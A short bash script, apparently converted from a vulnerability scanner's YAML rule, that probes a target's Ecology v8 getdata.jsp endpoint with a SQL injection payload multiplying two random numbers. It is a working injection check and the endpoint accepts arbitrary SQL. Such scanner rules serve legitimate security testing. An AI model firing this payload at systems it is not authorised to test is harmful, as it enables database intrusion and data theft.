#!/bin/bash
# Converted from pocs\ecology-v8-sqli.yml

r1=$(( $RANDOM % (9999 - 1000) + 1000 ))
r2=$(( $RANDOM % (9999 - 1000) + 1000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/js/hrm/getdata.jsp?cmd=getSelectAllId&sql=select+$r1*$r2+as+id"
